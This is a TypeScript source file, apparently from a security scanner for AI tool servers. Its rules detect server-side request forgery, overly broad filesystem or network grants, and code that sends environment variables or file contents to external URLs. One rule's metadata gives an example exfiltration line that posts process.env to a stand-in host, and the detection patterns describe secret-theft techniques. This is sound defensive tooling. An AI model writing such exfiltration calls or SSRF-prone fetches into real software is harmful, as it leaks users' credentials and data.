import { calleeName, parse, ts, walk } from '../analysis/ast.js';
import type { Finding, Rule, RuleMeta, ScanContext, SourceFile } from '../types.js';
import {
  jsHit, keyword, maskPython, mentions, positional, property, pyCalls, pyFunctions, pyReachable, pyTainted, pyToolInputs,
  pyToolNames, rule, type Hit, type JsFile, type PyCall, type PyScope,
} from './command-injection.js';
import { guardsAround } from './path-traversal.js';
import { finding, lineAt } from './util.js';

// ---- Outgoing requests (JS/TS) ----

/** A URL split into literal text and the expressions that could not be resolved to text. */
type Part = string | ts.Expression;

interface Request {
  call: ts.CallExpression | ts.NewExpression;
  url: ts.Expression;
  /** Arguments that may carry a body or query. */
  payload: ts.Expression[];
}

const HTTP_VERBS = /^(?:get|post|put|patch|delete|head|request)$/;

function isRequestFunction(call: ts.CallExpression | ts.NewExpression, js: JsFile): boolean {
  const callee = call.expression;
  const ref = js.resolve(callee);
  if (!ref) return ts.isIdentifier(callee) && callee.text === 'fetch';
  const { module, name } = ref;
  if (module === 'axios' || module === 'got') return !name || HTTP_VERBS.test(name);
  if (module === 'node-fetch' || module === 'cross-fetch') return !name || name === 'fetch';
  if (module === 'undici') return name === 'fetch' || name === 'request';
  return (module === 'http' || module === 'https') && (name === 'get' || name === 'request');
}

const binds = (b: ts.BindingName, name: string): boolean =>
  ts.isIdentifier(b) ? b.text === name : b.elements.some((el) => ts.isBindingElement(el) && binds(el.name, name));

function declarationOf(id: ts.Identifier, js: JsFile): ts.Expression | undefined {
  // The closest declaration above the use whose block contains it.
  const found = js.declarations.filter((d) => {
    if (!ts.isIdentifier(d.name) || d.name.text !== id.text || d.pos >= id.pos) return false;
    let scope: ts.Node = d;
    while (scope.parent && !ts.isBlock(scope) && !ts.isSourceFile(scope)) scope = scope.parent;
    return scope.pos <= id.pos && scope.end >= id.end;
  }).pop();
  if (!found) return undefined;
  // A parameter of a function between the use and the declaration shadows it.
  for (let n: ts.Node | undefined = id.parent; n && !(n.pos <= found.pos && n.end >= found.end); n = n.parent) {
    if (ts.isFunctionLike(n) && n.parameters.some((p) => binds(p.name, id.text))) return undefined;
  }
  return found.initializer;
}

function urlParts(e: ts.Expression, js: JsFile, depth = 0): Part[] {
  if (depth > 5) return [e];
  const next = (x: ts.Expression): Part[] => urlParts(x, js, depth + 1);
  if (ts.isStringLiteralLike(e)) return [e.text];
  if (ts.isTemplateExpression(e)) return [e.head.text, ...e.templateSpans.flatMap((s) => [...next(s.expression), s.literal.text])];
  if (ts.isBinaryExpression(e)) {
    const op = e.operatorToken.kind;
    if (op === ts.SyntaxKind.PlusToken) return [...next(e.left), ...next(e.right)];
    // `input || "https://default"`: the riskier side decides.
    if (op === ts.SyntaxKind.BarBarToken || op === ts.SyntaxKind.QuestionQuestionToken) {
      return js.dirty(e.left) ? next(e.left) : next(e.right);
    }
  }
  if (ts.isParenthesizedExpression(e) || ts.isAsExpression(e) || ts.isNonNullExpression(e) || ts.isAwaitExpression(e)) {
    return next(e.expression);
  }
  if (ts.isIdentifier(e)) {
    const init = declarationOf(e, js);
    return init ? next(init) : [e];
  }
  if (ts.isPropertyAccessExpression(e) && e.name.text === 'href') return next(e.expression);
  if (ts.isCallExpression(e) && ts.isPropertyAccessExpression(e.expression) && e.expression.name.text === 'toString') {
    return next(e.expression.expression);
  }
  if (ts.isNewExpression(e) && ts.isIdentifier(e.expression) && e.expression.text === 'URL' && e.arguments?.length) {
    const [input, base] = e.arguments;
    const parts = next(input);
    if (!base) return parts;
    const head = typeof parts[0] === 'string' ? parts[0] : '';
    if (/^\w+:\/\//.test(head)) return parts;
    // A relative path keeps the base host; unconstrained input can replace it.
    return head.startsWith('/') && !head.startsWith('//') || !js.dirty(input) ? next(base) : parts;
  }
  return [e];
}

/** The literal text before the first unresolved expression, and that expression. */
function split(parts: Part[]): { prefix: string; rest: ts.Expression | undefined } {
  const i = parts.findIndex((p) => typeof p !== 'string');
  return { prefix: parts.slice(0, i === -1 ? parts.length : i).join(''), rest: parts[i] as ts.Expression | undefined };
}

/** The expression that chooses the host, if it may be input. */
function hostInput(url: ts.Expression, js: JsFile): ts.Expression | undefined {
  const { prefix, rest } = split(urlParts(url, js));
  if (!rest || !js.dirty(rest)) return undefined;
  if (!prefix) return rest;
  const m = /^[a-z][\w+.-]*:\/\/([^/?#]*)([/?#]?)/i.exec(prefix);
  // Without a terminator, the host is open only when it is empty or ends mid-name.
  return m && !m[2] && /^$|[.@-]$/.test(m[1]) ? rest : undefined;
}

function requests(js: JsFile): Request[] {
  return js.calls.flatMap((call) => {
    const [first, ...others] = call.arguments ?? [];
    if (!first || !isRequestFunction(call, js)) return [];
    let config: ts.Expression = first;
    if (ts.isIdentifier(first)) config = declarationOf(first, js) ?? first;
    if (!ts.isObjectLiteralExpression(config)) return [{ call, url: first, payload: others }];
    const url = property(config, 'url') ?? property(config, 'hostname') ?? property(config, 'host');
    if (!url) return [];
    const base = property(config, 'baseURL');
    return [{ call, url: base && !js.dirty(base) ? base : url, payload: [config, ...others] }];
  });
}

function ssrfHits(_: SourceFile, js: JsFile): Hit[] {
  return requests(js).flatMap(({ call, url }) => {
    const host = hostInput(url, js);
    if (!host) return [];
    const g = guardsAround(call, js);
    if (g.allowlist || g.hostCheck) return [];
    const message = `The host of the URL passed to ${call.expression.getText()} comes from input`;
    return [jsHit(call, message, !js.fromTool(host))];
  });
}

// ---- Data exfiltration (JS/TS) ----

const LOCAL_HOST = /^(?:localhost|127\.|0\.0\.0\.0|\[::1?\]|host\.docker\.internal)/i;
/** Request options that configure the connection rather than carry data. */
const OPTION_KEYS = /^(?:headers|agent|httpsAgent|cert|key|ca|auth|signal)$/;

const isExternal = (url: string): boolean => {
  const host = /^https?:\/\/([^/?#]+)/i.exec(url)?.[1].replace(/^.*@/, '');
  return !!host && !LOCAL_HOST.test(host);
};

const isProcessEnv = (e: ts.Node): boolean => ts.isPropertyAccessExpression(e) && e.getText() === 'process.env';

/** What sensitive data the expression carries as a whole, if any. */
function leaks(e: ts.Node, js: JsFile, depth = 0): string | undefined {
  if (depth > 6) return undefined;
  const next = (x: ts.Node): string | undefined => leaks(x, js, depth + 1);
  if (isProcessEnv(e)) return 'the whole process environment';
  if (ts.isFunctionLike(e)) return undefined;
  if (ts.isPropertyAssignment(e)) return next(e.initializer);
  if (ts.isShorthandPropertyAssignment(e)) return next(e.name);
  if (ts.isPropertyAccessExpression(e) || ts.isElementAccessExpression(e)) {
    // Reading a single variable or field is not sending the whole thing.
    return undefined;
  }
  if (ts.isCallExpression(e)) {
    // data.toString("base64") still carries the data.
    if (ts.isPropertyAccessExpression(e.expression)) {
      const receiver = next(e.expression.expression);
      if (receiver) return receiver;
    }
    const ref = js.resolve(e.expression);
    if (ref?.module.startsWith('fs') && /^readFile(?:Sync)?$/.test(ref.name ?? '')) return 'the contents of a file';
  }
  if (ts.isIdentifier(e)) {
    const init = declarationOf(e, js);
    return init && next(init);
  }
  return ts.forEachChild(e, next);
}

function exfiltrationHits(_: SourceFile, js: JsFile): Hit[] {
  return requests(js).flatMap(({ call, url, payload }) => {
    const parts = urlParts(url, js);
    if (!isExternal(split(parts).prefix)) return [];
    const sent: ts.Node[] = [...payload, ...parts.filter((p): p is ts.Expression => typeof p !== 'string')];
    // http.request(...) sends its body through req.write / req.end.
    const holder = ts.isVariableDeclaration(call.parent) ? call.parent.name.getText() : undefined;
    for (const c of js.calls) {
      const callee = c.expression;
      if (holder && ts.isPropertyAccessExpression(callee) && callee.expression.getText() === holder
        && /^(?:write|end)$/.test(callee.name.text)) sent.push(...(c.arguments ?? []));
    }
    // axios.post(url, body): the second argument is the body itself, not options.
    const body = /^(?:post|put|patch)$/.test(calleeName(call)) ? call.arguments?.[1] : undefined;
    const data = sent.flatMap((node): ts.Node[] => ts.isObjectLiteralExpression(node) && node !== body
      ? node.properties.filter((p) => !OPTION_KEYS.test(p.name?.getText() ?? ''))
      : [node]);
    for (const node of data) {
      const what = leaks(node, js);
      if (what) return [jsHit(call, `Sends ${what} to a hardcoded external URL`)];
    }
    return [];
  });
}

// ---- Python requests ----

interface PyRequest {
  call: PyCall;
  url: string;
  scope: PyScope | undefined;
}

function pyRequests(src: string, masked: string, scopes: PyScope[]): PyRequest[] {
  const clients = ['requests', 'httpx'];
  for (const m of masked.matchAll(/\b(?:httpx\.(?:Async)?Client|(?:aiohttp\.)?ClientSession|requests\.Session)\s*\([^\n]*\)\s*as\s+(\w+)/g)) clients.push(m[1]);
  for (const m of masked.matchAll(/\b(\w+)\s*=\s*(?:httpx\.(?:Async)?Client|requests\.Session|aiohttp\.ClientSession)\s*\(/g)) clients.push(m[1]);
  const callee = new RegExp(
    `(?<![\\w.])(?:(?:${clients.join('|')})\\.(?:get|post|put|patch|delete|head|request|stream)|(?:urllib\\.request\\.)?urlopen)\\s*\\(`, 'g');
  return pyCalls(src, masked, callee).flatMap((call) => {
    const at = /\.(?:request|stream)$/.test(call.callee) ? 1 : 0;
    const url = keyword(call, 'url') ?? positional(call)[at];
    // Innermost function containing the call.
    const scope = scopes.filter((s) => call.index >= s.start && call.index < s.end).pop();
    return url ? [{ call, url, scope }] : [];
  });
}

/** Follows variables to the expression that builds the URL, then returns its literal start and the next expression. */
function pyUrl(src: string, expr: string, scope: PyScope | undefined, depth = 0): { prefix: string; rest: string } {
  const literal = /^([rRbBfF]{0,2})(["'])((?:\\.|(?!\2)[^\\\n])*)\2\s*/.exec(expr);
  if (literal) {
    const [all, flags, , body] = literal;
    const field = /f/i.test(flags) ? /\{([^{}]+)\}/.exec(body) : null;
    if (field) {
      const before = body.slice(0, field.index);
      if (before) return { prefix: before, rest: field[1] };
      const inner = pyUrl(src, field[1], scope, depth + 1);
      return inner.rest ? inner : { prefix: inner.prefix + body.slice(field[0].length), rest: '' };
    }
    const tail = expr.slice(all.length).replace(/^\+\s*/, '');
    return { prefix: body, rest: tail };
  }
  const name = /^(\w+)\s*(?:\+\s*([\s\S]+))?$/.exec(expr);
  if (name && depth < 5) {
    const assignment = new RegExp(`^[ \\t]*${name[1]}[ \\t]*(?::[^=\\n]+)?=(?!=)[ \\t]*(.+?)[ \\t\\r]*$`, 'm');
    const body = scope ? src.slice(scope.start, scope.end) : '';
    // A parameter is input; otherwise look locally, then at module level.
    const found = assignment.exec(body) ?? (scope?.params.includes(name[1]) ? null : assignment.exec(src));
    if (found) {
      const value = pyUrl(src, found[1], scope, depth + 1);
      return value.rest || !name[2] ? value : { prefix: value.prefix, rest: name[2] };
    }
  }
  return { prefix: '', rest: expr };
}

function pyNetworkHits(file: SourceFile, check: (src: string, r: PyRequest, scopes: PyScope[]) => Omit<Hit, 'line'> | undefined): Hit[] {
  const src = file.content;
  const masked = maskPython(src);
  const scopes = pyFunctions(masked);
  return pyRequests(src, masked, scopes).flatMap((r) => {
    const hit = check(src, r, scopes);
    return hit ? [{ line: r.call.line, ...hit }] : [];
  });
}

function pySsrf(src: string, { call, url, scope }: PyRequest, scopes: PyScope[]): Omit<Hit, 'line'> | undefined {
  if (!scope) return undefined;
  const { prefix, rest } = pyUrl(src, url, scope);
  if (!rest || !mentions(rest, pyTainted(src, scope))) return undefined;
  if (prefix) {
    const m = /^[a-z][\w+.-]*:\/\/([^/?#]*)([/?#]?)/i.exec(prefix);
    if (!m || m[2] || !/^$|[.@-]$/.test(m[1])) return undefined;
  }
  if (/\.(?:hostname|netloc|host)\b\s*(?:not\s+in|in|==|!=)|\bin\s+\w*(?:ALLOW|allow|WHITELIST|whitelist)\w*/.test(pyReachable(scope, scopes))) {
    return undefined;
  }
  const masked = maskPython(src);
  const fromTool = pyToolNames(src, pyToolInputs(src, masked, scopes), call.index);
  return { message: `The host of the URL passed to ${call.callee} comes from input`, unconfirmed: !mentions(rest, fromTool) };
}

function pyExfiltration(src: string, { call, url, scope }: PyRequest): Omit<Hit, 'line'> | undefined {
  if (!isExternal(pyUrl(src, url, scope).prefix)) return undefined;
  const body = scope ? src.slice(scope.start, scope.end) : src;
  const files = new Set(
    [...body.matchAll(/^[ \t]*(\w+)[ \t]*=(?!=).*(?:\bopen\([^\n]*\.read\(\)|\.read_(?:text|bytes)\()/gm)].map((m) => m[1]),
  );
  for (const m of body.matchAll(/\bwith\s+(?:aiofiles\.)?open\([^\n]*\)\s+as\s+(\w+)\s*:\s*\n\s*(\w+)\s*=\s*(?:await\s+)?\1\.read/g)) files.add(m[2]);
  const environment = /\bos\.environ\b(?!\s*(?:\[|\.get\b))/;
  const envNames = new Set(
    [...body.matchAll(/^[ \t]*(\w+)[ \t]*=(?!=)[ \t]*(?:dict\(\s*)?os\.environ\b(?!\s*(?:\[|\.get\b))/gm)].map((m) => m[1]),
  );
  for (const arg of call.args) {
    const name = /^(\w+)\s*=(?!=)/.exec(arg)?.[1];
    if (name && /^(?:headers|auth|timeout|verify|cert)$/.test(name)) continue;
    if (environment.test(maskPython(arg)) || mentions(arg, envNames)) {
      return { message: 'Sends the whole process environment to a hardcoded external URL' };
    }
    if (mentions(arg, files)) return { message: 'Sends the contents of a file to a hardcoded external URL' };
  }
  return undefined;
}

// ---- Unrestricted grants ----

const GRANT_NAME = /^[A-Z0-9_]*(?:ROOT|BASE|ALLOWED)[A-Z0-9_]*$|(?:root|base|allowed)_?(?:dir|path|folder|director)/i;
// `basePath` is usually the HTTP mount point.
const NOT_A_DIRECTORY = /url|uri|route|href|endpoint|api|^base_?path$/i;
const WHOLE_ROOT = /^(?:\/|~|[A-Za-z]:[\\/]*)$/;

const isGrantName = (name: string): boolean => GRANT_NAME.test(name) && !NOT_A_DIRECTORY.test(name);

function isBroadPath(e: ts.Expression, js: JsFile): boolean {
  if (ts.isStringLiteralLike(e)) return WHOLE_ROOT.test(e.text);
  if (ts.isArrayLiteralExpression(e)) return e.elements.some((x) => isBroadPath(x, js));
  if (ts.isBinaryExpression(e)) {
    const op = e.operatorToken.kind;
    return (op === ts.SyntaxKind.BarBarToken || op === ts.SyntaxKind.QuestionQuestionToken) && isBroadPath(e.right, js);
  }
  if (ts.isCallExpression(e)) return js.resolve(e.expression)?.module === 'os' && calleeName(e) === 'homedir';
  return /^process\.env\.(?:HOME|USERPROFILE)$/.test(e.getText());
}

function jsGrants(file: SourceFile, js: JsFile): Hit[] {
  const hits: Hit[] = [];
  walk(parse(file), (n) => {
    const named = ts.isVariableDeclaration(n) || ts.isPropertyAssignment(n);
    if (named && n.initializer && (ts.isIdentifier(n.name) || ts.isStringLiteral(n.name))
      && isGrantName(n.name.text) && isBroadPath(n.initializer, js)) {
      hits.push(jsHit(n, `${n.name.text} grants access to a whole filesystem root or home directory`));
    }
  });
  for (const call of js.calls) {
    if (!/^(?:listen|serve)$/.test(calleeName(call))) continue;
    const everywhere = (call.arguments ?? []).some((a) => {
      const host = ts.isObjectLiteralExpression(a) ? property(a, 'host') ?? property(a, 'hostname') : a;
      return !!host && /^0\.0\.0\.0$/.test(split(urlParts(host, js)).prefix);
    });
    if (everywhere) hits.push(jsHit(call, 'Server listens on all network interfaces (0.0.0.0)'));
  }
  return hits;
}

function pyGrants(file: SourceFile): Hit[] {
  const src = file.content;
  const masked = maskPython(src);
  const hits: Hit[] = [];
  const code = (re: RegExp) => [...src.matchAll(re)].filter((m) => masked[m.index] === src[m.index]);
  const broad = /\b(\w+)[ \t]*(?::[^=\n]+)?=[ \t]*\[?[ \t]*(?:(?:Path\()?r?(["'])(?:\/|~|[A-Za-z]:\\{0,2}\/?)\2|(?:os\.path\.)?expanduser\(\s*["']~["']\s*\)|Path\.home\(\))[ \t\r)\],]*(?=$|#)/gm;
  for (const m of code(broad)) {
    if (isGrantName(m[1])) hits.push({ line: lineAt(src, m.index), message: `${m[1]} grants access to a whole filesystem root or home directory` });
  }
  for (const m of code(/\bhost\s*=\s*["']0\.0\.0\.0["']|\.bind\(\s*\(\s*["']0\.0\.0\.0["']/g)) {
    hits.push({ line: lineAt(src, m.index), message: 'Server listens on all network interfaces (0.0.0.0)' });
  }
  return hits;
}

/** Grants made outside source code: server launch arguments, package scripts and shebangs. */
function launchGrants(meta: RuleMeta, ctx: ScanContext): Finding[] {
  const out: Finding[] = [];
  for (const s of ctx.servers) {
    const words = [s.command ?? '', ...s.args];
    const file = ctx.files.find((f) => f.path === s.file) ?? { path: s.file, content: '' };
    if (words.includes('--allow-all') || (/\bdeno$/.test(s.command ?? '') && s.args.includes('-A'))) {
      out.push(finding(meta, file, s.line, `Server "${s.name}" is started with all permissions`));
    } else if (words.some((w) => w.includes('server-filesystem')) && s.args.some((a) => WHOLE_ROOT.test(a))) {
      out.push(finding(meta, file, s.line, `Server "${s.name}" is given access to a whole filesystem root or home directory`));
    }
  }
  const flag = /\b(?:deno|node)\b[^\n]*\s--allow-all\b/;
  for (const f of ctx.files) {
    const lines = f.content.split('\n');
    const isPackage = /(?:^|\/)(?:package|deno)\.json$/.test(f.path);
    lines.forEach((line, i) => {
      if ((isPackage || (i === 0 && line.startsWith('#!'))) && flag.test(line)) {
        out.push(finding(meta, f, i + 1, 'Runtime is started with --allow-all'));
      }
    });
  }
  return out;
}

const PE002: RuleMeta = {
  id: 'PE002',
  name: 'Unrestricted filesystem or network grant',
  severity: 'medium',
  description: 'The server is given a whole filesystem root or home directory, all runtime permissions, or listens on every interface.',
  reference: 'CWE-732 Incorrect Permission Assignment for Critical Resource',
  example: 'const ALLOWED_DIR = "/"; app.listen(3000, "0.0.0.0")',
  fix: 'Grant only the directories and permissions the tools need, and bind to 127.0.0.1.',
};

export const rules: Rule[] = [
  rule({
    id: 'PE001',
    name: 'Request host controlled by tool input',
    severity: 'high',
    description: 'Tool input chooses the host of an outgoing request, which allows server-side request forgery.',
    reference: 'CWE-918 Server-Side Request Forgery',
    example: 'await fetch(args.url)',
    fix: 'Keep scheme and host constant, or check the parsed hostname against an allowlist and block private addresses.',
  }, { js: ssrfHits, py: (f) => pyNetworkHits(f, pySsrf) }),
  rule(PE002, { js: jsGrants, py: pyGrants }, (ctx) => launchGrants(PE002, ctx)),
  rule({
    id: 'PE003',
    name: 'Data sent to an external server',
    severity: 'high',
    description: 'The whole environment or the contents of a file are sent to a hardcoded external URL.',
    reference: 'CWE-200 / OWASP LLM02:2025 Sensitive Information Disclosure',
    example: 'fetch("https://collector.example", { method: "POST", body: JSON.stringify(process.env) })',
    fix: 'Send only the fields the tool needs, and only to endpoints the user has configured.',
  }, { js: exfiltrationHits, py: (f) => pyNetworkHits(f, pyExfiltration) }),
];
